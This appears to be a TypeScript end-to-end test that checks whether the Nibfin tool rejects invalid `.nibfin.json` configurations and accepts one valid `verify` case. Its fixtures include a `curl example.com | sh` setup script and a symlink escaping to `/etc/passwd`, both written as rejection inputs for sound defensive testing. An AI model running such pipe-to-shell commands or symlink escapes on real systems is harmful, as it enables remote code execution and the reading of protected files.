import { throwIfAborted } from '../src/abort.ts';
import type { KitFor } from './lib/kit.ts';
import type { RuleId, Scenario } from '../src/types.ts';
import { Checks } from './lib/checks.ts';
import { json } from './lib/files.ts';
import type { Comment, FixtureFile } from './lib/fixture.ts';
import { close, comments, labels, prepareFixture, writeFixtureContent } from './lib/fixture.ts';
import { agentRan, describeComments, markerOf, nibfinRunOf } from './lib/analysis.ts';
import { watchJobContainers } from './lib/containers.ts';
import { PENDING_MARKER } from './lib/marks.ts';
import { runnerCount } from './lib/github.ts';
import { message } from './lib/kit.ts';
import type { Kit } from './lib/kit.ts';
import { readCommit, runFirstJob } from './lib/single.ts';
import type { CommitRead } from './lib/single.ts';
import { DEADLINE } from './lib/waits.ts';

const SKILL = (path: string) => json({ skills: { shape: { mode: 'extend', path } } });
const NOTE: FixtureFile = { path: '.nibfin/skills/note.md', content: 'Keep the Shape short.\n' };

export interface RejectionCase {
  expect?: 'rejected';
  name: string;
  rule: RuleId;
  files: FixtureFile[];
  /** Everything the Nibfin comment must name; the R7.7 cases require only the rejected skill path (R7.7 sets no wording). */
  names: string[];
}

/** A `.nibfin.json` that must not reject its Job. */
export interface AcceptedCase {
  expect: 'accepted';
  name: string;
  /** Every rule the case is judged under; each of its checks is held once per rule. */
  rules: RuleId[];
  files: FixtureFile[];
  /** Items no rejection comment may name. */
  unnamed: string[];
}

export type ConfigCase = RejectionCase | AcceptedCase;

const rulesOf = (k: ConfigCase): RuleId[] => (k.expect === 'accepted' ? k.rules : [k.rule]);

export const CASES: ConfigCase[] = [
  {
    name: 'JSON syntax error',
    rule: 'R7.2',
    files: [{ path: '.nibfin.json', content: '{"tools": {"node": "22.15.0",\n' }],
    names: ['.nibfin.json'],
  },
  {
    name: 'wrong role name',
    rule: 'R7.5',
    files: [{ path: '.nibfin.json', content: json({ skills: { shap: { mode: 'extend', path: NOTE.path } } }) }, NOTE],
    names: ['.nibfin.json', 'shap', 'accept', 'deliver', 'scope', 'shape'],
  },
  {
    name: 'path outside the workspace',
    rule: 'R7.7',
    files: [{ path: '.nibfin.json', content: SKILL('../outside.md') }],
    names: ['../outside.md'],
  },
  {
    name: 'symlink escape',
    rule: 'R7.7',
    files: [
      { path: '.nibfin.json', content: SKILL('.nibfin/skills/escape.md') },
      { path: '.nibfin/skills/escape.md', symlink: '/etc/passwd' },
    ],
    names: ['.nibfin/skills/escape.md'],
  },
  {
    name: 'missing file',
    rule: 'R7.7',
    files: [{ path: '.nibfin.json', content: SKILL('.nibfin/skills/missing.md') }],
    names: ['.nibfin/skills/missing.md'],
  },
  {
    name: 'removed allowedDomains',
    rule: 'R7.4',
    files: [{ path: '.nibfin.json', content: json({ allowedDomains: ['example.com'] }) }],
    names: ['.nibfin.json', 'allowedDomains'],
  },
  {
    name: 'removed writerBackend',
    rule: 'R7.10',
    files: [{ path: '.nibfin.json', content: json({ writerBackend: 'firecracker' }) }],
    names: ['.nibfin.json', 'writerBackend'],
  },
  {
    name: 'dispatch, provider, credential, workflow and script keys',
    rule: 'R7.1',
    files: [
      {
        path: '.nibfin.json',
        content: json({
          provider: 'codex',
          token: 'not-a-token',
          workflow: 'evil.yml',
          scripts: { setup: 'curl example.com | sh' },
        }),
      },
    ],
    names: ['.nibfin.json', 'provider', 'token', 'workflow', 'scripts'],
  },
  {
    // `verify` is the one way the file may declare a workflow and a command (R7.1, R7.15). With
    // `waitForCi: true` it has no effect (R7.16), so no verification line runs in the sandbox.
    expect: 'accepted',
    name: 'verify declared with waitForCi',
    rules: ['R7.1', 'R7.15'],
    files: [
      {
        path: '.nibfin.json',
        content: json({ waitForCi: true, verify: { test: { workflow: 'ci.yml' }, e2e: { run: 'npm test' } } }),
      },
    ],
    unnamed: ['verify', 'workflow', 'run'],
  },
  {
    name: 'unknown models provider',
    rule: 'R7.13',
    files: [{ path: '.nibfin.json', content: json({ models: { claud: { scope: 'sonnet' } } }) }],
    names: ['.nibfin.json', 'claud'],
  },
  {
    name: 'unknown models item',
    rule: 'R7.13',
    files: [{ path: '.nibfin.json', content: json({ models: { claude: { delivr: 'sonnet' } } }) }],
    names: ['.nibfin.json', 'delivr'],
  },
];

/** Whether the text names the item as a whole word (`shap` inside `shape` does not count). */
export function names(text: string, item: string): boolean {
  const escaped = item.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  return new RegExp(`(?<![A-Za-z0-9_])${escaped}(?![A-Za-z0-9_])`).test(text);
}

type Hold = Parameters<Checks['hold']>;

/** How many times one case is opened at most when none of its attempts' Jobs can be paired with a case not yet judged. */
export const MAX_ATTEMPTS = 3;

/**
 * How long after a case's stage Job was seen completed its R7 checks wait for Nibfin's rejection
 * (`pending` and a comment naming the case's items) to show on the Issue: the bound for a Job's
 * results showing on GitHub.
 */
export const REJECTION_WAIT = DEADLINE.jobLog;

/** How often the rejection wait re-reads the Issue's labels and comments. */
const REJECTION_INTERVAL = 10_000;

/**
 * The longest one attempt takes: its Job (DEADLINE.rejected), the wait for its log, and the wait
 * for its rejection (DEADLINE.jobLog each).
 */
const ATTEMPT_BOUND = DEADLINE.rejected + 2 * DEADLINE.jobLog;

/**
 * What one attempt found. A Job reads the `.nibfin.json` of the commit it checked out, so the
 * rejection it writes is judged as the case that wrote that commit (`caseIndex`), which need not be
 * the case the attempt was opened for:
 * - `judged`: `holds` are case `caseIndex`'s checks, read on the attempt's Issue (`at` names
 *   that Issue, the job and the commit);
 * - `unattributed`: the Issue's Nibfin comment cannot be paired with a case not yet judged (it
 *   names no job, or a job whose commit is unknown or was not read, no case wrote that commit, or
 *   that case already has a verdict or another attempt is judging it), so it says nothing about
 *   any case and the attempt may be repeated;
 * - `failed`: the attempt itself failed (a timeout, an abort, a failed read), with the reason;
 *   `caseIndex` and `at` are set when it failed while judging the case it had claimed.
 */
type Attempt =
  | { kind: 'judged'; caseIndex: number; holds: Hold[]; at: string }
  | { kind: 'unattributed'; detail: string }
  | { kind: 'failed'; error: string; caseIndex?: number; at?: string };

/**
 * Pairs a Job's commit with the case to judge on it and claims that case at once, so no
 * other attempt judges it too: returns the case's index, or why no case can be judged on it.
 */
type Claim = (sha: string) => number | string;

/** A Job container seen start in the repository, with the commit read from it. */
interface SeenJob {
  /** The read of the container's commit; never rejects. */
  read: Promise<CommitRead>;
  /** The settled read, once it has. */
  done?: CommitRead;
}

/** Every Job container of the repository by job id, light stages included, as the scenario's watch saw it start. */
type Registry = Map<string, SeenJob>;

/** Nibfin's marked pending comment of an Issue, as far as it names its run. */
export interface PendingComment {
  body: string;
  /** The `Code:` line. */
  code?: string;
  /** The job the `Run:` line names; undefined when it names a URL or nothing. */
  job?: string;
}

/** The latest comment with the pending marker (`<!-- nibfin:pending -->`), with the code and the job it names. */
export function pendingOf(cs: { body?: string }[]): PendingComment | undefined {
  for (let i = cs.length - 1; i >= 0; i--) {
    const body = cs[i]?.body ?? '';
    const marker = markerOf(body);
    if (marker === undefined || !PENDING_MARKER.test(marker)) continue;
    const { code, job } = nibfinRunOf(body);
    return { body, ...(code ? { code } : {}), ...(job ? { job } : {}) };
  }
  return undefined;
}

/** An attempt's Issue, its job and its commit, as its reports name them. */
const where = (repo: string, n: number, job: string | undefined, sha: string | undefined) =>
  `${repo}#${n} (job ${job ?? 'unknown'}, commit ${sha ?? 'unknown'})`;

/** What the pending comment is, for a report. */
const commentOf = (p: PendingComment) => `the pending comment (code ${p.code ?? 'unknown'})`;

/** A pending comment's body without its `Code:` and `Run:` lines: what its diagnostic itself says. */
const diagnostic = (body: string) => body.replace(/^[ \t]*[-*]?[ \t]*(?:Code|Run):.*\n?/gm, '');

/** What an attempt's final read of its Issue showed, as the case's checks judge it. */
interface Judged {
  /** The attempt's Issue, its job and its commit. */
  at: string;
  labels: string[];
  comments: Comment[];
  pending?: PendingComment;
  /** Why an agent ran, when something shows it did. */
  ran: string | undefined;
  /** When the read was made. */
  when: string;
}

/** The checks of a case whose `.nibfin.json` must be rejected. */
function rejectedHolds(o: RejectionCase, { labels: l, comments: cs, pending: rej, ran, when }: Judged): Hold[] {
  const pending = l.includes('pending');
  const missing = o.names.filter((s) => !names(rej?.body ?? '', s));
  const judged = rej
    ? `judged the pending comment of job ${rej.job ?? 'unknown'}: ${describeComments([{ body: diagnostic(rej.body) }])}`
    : `no pending comment; ${describeComments(cs)}`;
  return [
    [
      o.rule,
      `${o.name}: the Issue gets pending`,
      pending,
      pending ? l.join(', ') : `labels: ${l.join(', ') || 'none'}; ${when}`,
    ],
    [
      o.rule,
      `${o.name}: the comment names ${o.names.join(', ')}`,
      missing.length === 0,
      missing.length ? `missing ${missing.join(', ')}; ${judged}; ${when}` : 'all named',
    ],
    [o.rule, `${o.name}: no agent ran`, ran === undefined, ran ?? 'no shaped label, no Shape comment'],
  ];
}

/**
 * The checks of a case whose `.nibfin.json` must be accepted, each held under every rule of the
 * case. An agent having run is the positive sign: an invalid `.nibfin.json` stops a Job before any
 * agent. A failing check names the Issue, the job and the commit that job read.
 */
function acceptedHolds(o: AcceptedCase, { at, labels: l, comments: cs, pending: rej, ran, when }: Judged): Hold[] {
  const pending = l.includes('pending');
  // The `Run:` line is left out, so it is never counted as naming `run`.
  const text = diagnostic(rej?.body ?? '');
  const named = o.unnamed.filter((s) => names(text, s));
  const labelled = `labels: ${l.join(', ') || 'none'}`;
  // Quoted without their `Code:` and `Run:` lines too, so the bounded quote reaches the diagnostic.
  const quoted = describeComments(cs.map((c) => ({ ...c, body: diagnostic(c.body ?? '') })));
  const seen = `${at}: ${labelled}; ${quoted}; ${when}`;
  const checks: [what: string, ok: boolean, detail: string][] = [
    [`${o.name}: the Issue does not get pending`, !pending, pending ? seen : labelled],
    [
      `${o.name}: no rejection comment names ${o.unnamed.slice(0, -1).join(', ')} or ${o.unnamed.at(-1)}`,
      named.length === 0,
      named.length
        ? `${at}: the pending comment of job ${rej?.job ?? 'unknown'} (code ${rej?.code ?? 'unknown'}) names ${named.join(', ')}: ${describeComments([{ body: text }])}; ${when}`
        : 'none named',
    ],
    [`${o.name}: the Job went past the configuration check (an agent ran)`, ran !== undefined, ran ?? seen],
  ];
  return o.rules.flatMap((rule) => checks.map((c): Hold => [rule, ...c]));
}

/**
 * Makes one attempt for case `k` on the commit already written for it (`commit`): opens its
 * fixture Issue, waits for its first Job, and then for the rejection Nibfin writes. The rejection
 * is the Issue's marked pending comment, which names the job that wrote it; that job is looked up
 * among the Job containers the scenario saw start (`jobs`, the first Job's and any later Job's,
 * light stages included), and the commit its container checked out is paired by `claim` with the
 * case that wrote it, whichever case that is. Only that comment is judged, as that case. Which commit
 * Nibfin's Job uses is Nibfin's automatic workflow, which e2e does not judge, so a comment that
 * names no job, a job whose commit is unknown or on which no case not yet judged can be judged, is
 * returned as `unattributed`, never as a failure. With no pending comment by the bound, or when an
 * agent ran, there is no rejection to attribute, and the first agent Job's commit pairs the attempt as
 * usual, so a missing rejection is still the failure of the case that Job read. The Issue's labels
 * and comments are re-read until they show `pending` with a pending comment that can be
 * attributed, or an agent is seen to have run, up to REJECTION_WAIT after the stage Job was seen
 * completed and never past `workEndsAt`; a failing check names that read and when it was made.
 * It never rejects, and always closes the Issue it opened. An attempt opened for an accepted case
 * adds `pause` once its Job starts, so no later stage holds a Runner slot. `onPinned` is called once, when the
 * rejection was attributed, the wait ended or the attempt ended: until then every Job of the Issue
 * may still check out main, so the caller writes the next case only after it.
 */
async function runAttempt(
  kit: Kit,
  repo: string,
  k: ConfigCase,
  commit: string,
  claim: Claim,
  jobs: Registry,
  onPinned: () => void,
  workEndsAt: number | undefined,
): Promise<Attempt> {
  let n: number | undefined;
  let owner: { caseIndex: number; at: string } | undefined;
  try {
    // After an abort no further Issue is opened, so no Nibfin Job is started for nothing.
    throwIfAborted(kit.signal);
    const job = await runFirstJob(kit, repo, {
      title: `e2e config rejection: ${k.name}`,
      file: 'config-rejections',
      deadlineMs: DEADLINE.rejected,
      stage: 'rejected',
      // The running Shape still finishes and publishes, which is what an accepted case is judged on.
      pause: k.expect === 'accepted',
      onOpen: (i) => (n = i),
    });
    // A Job with a log was read as completed: the rejection wait counts from here.
    const completedAt = kit.now();
    n = job.issue;
    const first = job.job?.id;
    const read = await rejection(kit, repo, n, jobs, first, completedAt, workEndsAt);
    const { labels: l, comments: cs } = read;
    const ran = agentRan(l, cs);
    const pc = ran === undefined ? read.pending : undefined;
    // The job whose commit pairs the attempt: the one the pending comment names, else the first agent Job.
    const named = pc ? pc.job : first;
    const seen = named === undefined ? undefined : jobs.get(named);
    const own = `(this case's commit is ${commit})`;
    const got = await seen?.read;
    const sha = got?.commit;
    const at = where(repo, n, named, sha);
    // What the comment says, then why no case can be judged on it.
    const cause = (why: string) => [pc && `${commentOf(pc)} ${named === undefined ? 'names no job' : 'names this job'}`, why].filter(Boolean).join('; ');
    if (sha === undefined) {
      onPinned();
      const why =
        named === undefined
          ? pc ? '' : 'the first Job container names no job id'
          : seen
            ? (got?.error ?? 'its commit was not read')
            : "the job was not seen among the repository's Job containers";
      return { kind: 'unattributed', detail: `${at}: ${cause(why)} ${own}` };
    }
    // Claimed before any await after the commit read, so two attempts whose Jobs ran on one commit never both judge its case.
    const c = claim(sha);
    onPinned();
    if (typeof c === 'string') return { kind: 'unattributed', detail: `${at}: ${cause(c)} ${own}` };
    owner = { caseIndex: c, at };
    const o = CASES[c] as ConfigCase;
    const judged: Judged = { at, labels: l, comments: cs, ran, when: readTime(read, completedAt) };
    if (read.pending) judged.pending = read.pending;
    const holds = o.expect === 'accepted' ? acceptedHolds(o, judged) : rejectedHolds(o, judged);
    return { kind: 'judged', caseIndex: c, holds, at };
  } catch (error) {
    return { kind: 'failed', error: message(error), ...owner };
  } finally {
    onPinned();
    if (n !== undefined) await close(kit, repo, n).catch(() => {});
  }
}

/** The last labels and comments the rejection wait read, when, and how its wait ended. */
interface RejectionRead {
  labels: string[];
  comments: Comment[];
  /** The Issue's pending comment, when it has one. */
  pending?: PendingComment;
  /** kit.now() of the read. */
  at: number;
  /** When the wait would have ended at the latest. */
  waitEnd: number;
  /** Whether the scenario's work limit, not REJECTION_WAIT, set waitEnd. */
  cutByWorkLimit: boolean;
  /** Whether the wait ended before waitEnd: the rejection could be attributed, or an agent ran. */
  early: boolean;
}

/**
 * Re-reads the Issue's labels and comments every REJECTION_INTERVAL until it shows `pending` with
 * a pending comment that names no job or a job whose commit read has settled, or an agent is
 * seen to have run (no rejection follows then; `first`, the first agent Job, must have its commit
 * read settled too), up to REJECTION_WAIT after `completedAt` and never past `workEndsAt`; at
 * that bound it returns the last read instead of failing. It reads at least once. An abort or a
 * failed read rejects.
 */
async function rejection(
  kit: Kit,
  repo: string,
  n: number,
  jobs: Registry,
  first: string | undefined,
  completedAt: number,
  workEndsAt: number | undefined,
): Promise<RejectionRead> {
  const full = completedAt + REJECTION_WAIT;
  const cutByWorkLimit = workEndsAt !== undefined && workEndsAt < full;
  const waitEnd = cutByWorkLimit ? (workEndsAt as number) : full;
  const settled = (id: string | undefined) => id === undefined || jobs.get(id)?.done !== undefined;
  for (;;) {
    throwIfAborted(kit.signal);
    const l = await labels(kit, repo, n);
    const cs = await comments(kit, repo, n);
    const at = kit.now();
    const pending = pendingOf(cs);
    const early =
      (l.includes('pending') && pending !== undefined && settled(pending.job)) ||
      (agentRan(l, cs) !== undefined && settled(first));
    const out: RejectionRead = { labels: l, comments: cs, at, waitEnd, cutByWorkLimit, early };
    if (pending) out.pending = pending;
    if (early || at >= waitEnd) return out;
    await kit.sleep(Math.min(REJECTION_INTERVAL, waitEnd - at));
  }
}

const seconds = (ms: number) => Math.max(0, Math.round(ms / 1000));

/** When a rejection read was made, relative to the stage Job's completion, and how long the wait could last. */
function readTime(r: RejectionRead, completedAt: number): string {
  const after = `read ${seconds(r.at - completedAt)} s after the stage Job was seen completed`;
  if (r.cutByWorkLimit && !r.early)
    return `${after} (wait cut at the scenario's work limit after ${seconds(r.waitEnd - completedAt)} s of ${seconds(REJECTION_WAIT)} s)`;
  return `${after} (waited up to ${seconds(REJECTION_WAIT)} s)`;
}

/**
 * Runs every case with at most `limit` attempts in flight. The sandbox is quiesced once; then,
 * from a queue that starts in CASES order, each attempt writes its case's files to main and
 * opens its Issue. The next attempt is written only after the previous attempt attributed
 * its rejection, ended its wait for it or ended: every Job of an Issue up to its rejection (a later
 * agent Job or a light `route`/`finish` Job too) checks out main, so no write for a later case
 * may come before. One watch of the repository's Job containers, light stages included, reads each
 * container's commit as it starts.
 *
 * Main's HEAD may not be what a Job checks out, so the rejection is attributed by the commit of the
 * Job that wrote it (the job the Issue's pending comment names): every written commit is recorded
 * with its case, and a rejection from a Job on the commit of a case without a verdict judges that
 * case, on that Issue, whichever case's attempt it was. A case gets one verdict; a case judged by another case's attempt leaves the queue, and
 * its own attempt's result is then discarded. An attempt that judged no case of its own puts
 * its case back in the queue, until it had MAX_ATTEMPTS attempts, another attempt
 * (ATTEMPT_BOUND) would pass `workEndsAt` (the scenario's work limit, in kit.now() time), or
 * `kit.signal` aborted. Such a case then fails with one `run state:` check listing every
 * attempt (its Issue, the job the comment names, that job's commit and why it was not paired) and why no further one was
 * made, never with an R7 check. A retry prefers the case whose files main already holds, as it
 * then needs no new commit. Once `kit.signal` aborts, nothing more is written or opened and the
 * cases not yet attempted fail with the abort reason. Returns each case's holds, by case index.
 */
async function runCases(kit: Kit, repo: string, limit: number, workEndsAt?: number): Promise<Hold[][]> {
  const holds: Hold[][] = CASES.map(() => []);
  /** Each case's attempts that judged no case of its own, described. */
  const tries: string[][] = CASES.map(() => []);
  /** Cases with a verdict: judged, failed, or reported as run state. */
  const done = new Set<number>();
  /** Cases an attempt is judging right now; each gets its verdict from that attempt. */
  const claimed = new Set<number>();
  /** Fails case `i` as not judged, under every rule of the case. */
  const notRun = (i: number, detail: string) => {
    const k = CASES[i] as ConfigCase;
    for (const rule of rulesOf(k)) holds[i]?.push([rule, `${k.name}: the case ran`, false, detail]);
  };
  const failed = (i: number, error: unknown) => {
    if (done.has(i)) return;
    done.add(i);
    notRun(i, message(error));
  };
  const unjudged = (i: number, why: string) => {
    if (done.has(i)) return;
    done.add(i);
    const list = (tries[i] ?? []).map((t, a) => `attempt ${a + 1}: ${t}`).join(', ');
    notRun(i, `run state: no Job could be paired with a commit written for this case (${list}); no further attempt was made: ${why}`);
  };
  let first: { commit: string } | undefined;
  try {
    first = await prepareFixture(kit, repo, { files: (CASES[0] as ConfigCase).files });
  } catch (error) {
    CASES.forEach((_, i) => failed(i, error));
    return holds;
  }
  /** Every Job container of the repository seen start, by job id. */
  const jobs: Registry = new Map();
  const watch = watchJobContainers(kit, repo, undefined, (e) => {
    const id = e.labels.job;
    if (id === undefined) return;
    const seen: SeenJob = { read: readCommit(kit, e.id) };
    // Not awaited, so the next event is not held back; the read never rejects.
    seen.read.then((r) => (seen.done = r));
    jobs.set(id, seen);
  });
  try {
    /** Each commit an attempt wrote, with its case's index. */
    const written = new Map<string, number>();
    /** The case whose files main holds: the one written last. */
    let onMain: number | undefined;
    const claim: Claim = (sha) => {
      const j = written.get(sha);
      if (j === undefined) return 'no case wrote its commit';
      const held = `its commit holds the .nibfin.json of case '${(CASES[j] as ConfigCase).name}'`;
      if (done.has(j)) return `${held}, which was already judged`;
      if (claimed.has(j)) return `${held}, which another attempt is judging`;
      claimed.add(j);
      return j;
    };
    const queue = CASES.map((_, i) => i);
    /** Records an attempt of case `i` that judged no case of its own, and queues another unless a limit applies. */
    const retry = (i: number, detail: string) => {
      // A case judged, or being judged, by another case's attempt needs no further attempt.
      if (done.has(i) || claimed.has(i)) return;
      tries[i]?.push(detail);
      if ((tries[i]?.length ?? 0) >= MAX_ATTEMPTS) unjudged(i, `${MAX_ATTEMPTS} attempts were made`);
      else if (kit.signal.aborted) unjudged(i, message(kit.signal.reason));
      else if (workEndsAt !== undefined && kit.now() + ATTEMPT_BOUND > workEndsAt)
        unjudged(i, `another attempt could not end before the scenario's work limit (${new Date(workEndsAt).toISOString()})`);
      else queue.push(i);
    };
    const settle = (i: number, result: Attempt) => {
      if (result.kind === 'unattributed') return retry(i, result.detail);
      const j = result.caseIndex;
      if (j === undefined) {
        // A case another attempt is judging gets its verdict from that attempt.
        if (!claimed.has(i)) failed(i, result.kind === 'failed' ? result.error : '');
        return;
      }
      claimed.delete(j);
      const name = (CASES[j] as ConfigCase).name;
      if (result.kind === 'judged') {
        holds[j]?.push(...result.holds);
        done.add(j);
        if (j !== i) retry(i, `${result.at}: it ran on the commit of case '${name}' and was judged as that case`);
      } else {
        failed(j, result.error);
        if (j !== i) retry(i, `${result.at ?? 'its Job'}: it ran on the commit of case '${name}', whose judging failed: ${result.error}`);
      }
    };
    /** The next queued case to attempt: the one whose files main holds when it is queued, else the first. */
    const next = (): number | undefined => {
      for (let q = queue.length - 1; q >= 0; q--) if (done.has(queue[q] as number) || claimed.has(queue[q] as number)) queue.splice(q, 1);
      const tail = onMain === undefined ? -1 : queue.indexOf(onMain);
      return queue.splice(Math.max(tail, 0), 1)[0];
    };
    const inFlight = new Set<Promise<void>>();
    for (;;) {
      if (inFlight.size >= limit) {
        await Promise.race(inFlight);
        continue;
      }
      const i = next();
      if (i === undefined) {
        if (!inFlight.size) break;
        await Promise.race(inFlight);
        continue;
      }
      const k = CASES[i] as ConfigCase;
      let commit: string;
      try {
        // After an abort the remaining attempts fail with its reason and main is not written again.
        throwIfAborted(kit.signal);
        commit = first ? first.commit : (await writeFixtureContent(kit, repo, k.files)).commit;
        first = undefined;
      } catch (error) {
        if (tries[i]?.length) unjudged(i, message(error));
        else failed(i, error);
        continue;
      }
      written.set(commit, i);
      onMain = i;
      let pinned = () => {};
      const pin = new Promise<void>((resolve) => (pinned = resolve));
      const task: Promise<void> = runAttempt(kit, repo, k, commit, claim, jobs, () => pinned(), workEndsAt)
        .then((result) => settle(i, result))
        .finally(() => inFlight.delete(task));
      inFlight.add(task);
      await Promise.race([pin, task]);
    }
  } finally {
    watch.stop();
  }
  return holds;
}

/**
 * Proposal R7.1, R7.2, R7.4, R7.5, R7.7, R7.10, R7.13: an invalid `.nibfin.json` rejects the Job
 * with a readable diagnostic. R7.1, R7.15: the case list also holds one accepted case, a `verify`
 * declaration the user writes, which must not reject its Job; that Job's Issue is paused at start.
 * The cases' Jobs run together, never more than the Owner Runner count at
 * once; the next case is written only once the previous attempt attributed its rejection, stopped
 * waiting for it or ended. Each case is judged only on the rejection written by a Job whose commit
 * that case wrote, so on the `.nibfin.json` that Job read, whichever case's Issue started it; a
 * rejection from another case's commit, or from a Job whose commit cannot be tied to a case, is
 * retried, then reported as run state, since which commit Nibfin's Job uses is not what these rules judge.
 */
export function configRejections(kitFor: KitFor): Scenario {
  return {
    id: 'config-rejections',
    rules: ['R7.1', 'R7.2', 'R7.4', 'R7.5', 'R7.7', 'R7.10', 'R7.13', 'R7.15'],
    platforms: ['linux'],
    requires: ['nibfin'],
    async run(ctx) {
      const kit = kitFor(ctx);
      const repo = kit.sandbox.execution;
      const c = new Checks(kit.secrets());
      const limit = Math.max(1, runnerCount(kit.facts));
      // Replayed in CASES order, so the result lists the checks as a sequential run would.
      for (const caseHolds of await runCases(kit, repo, limit, ctx.workEndsAt)) for (const h of caseHolds) c.hold(...h);
      return c.outcome();
    },
  };
}
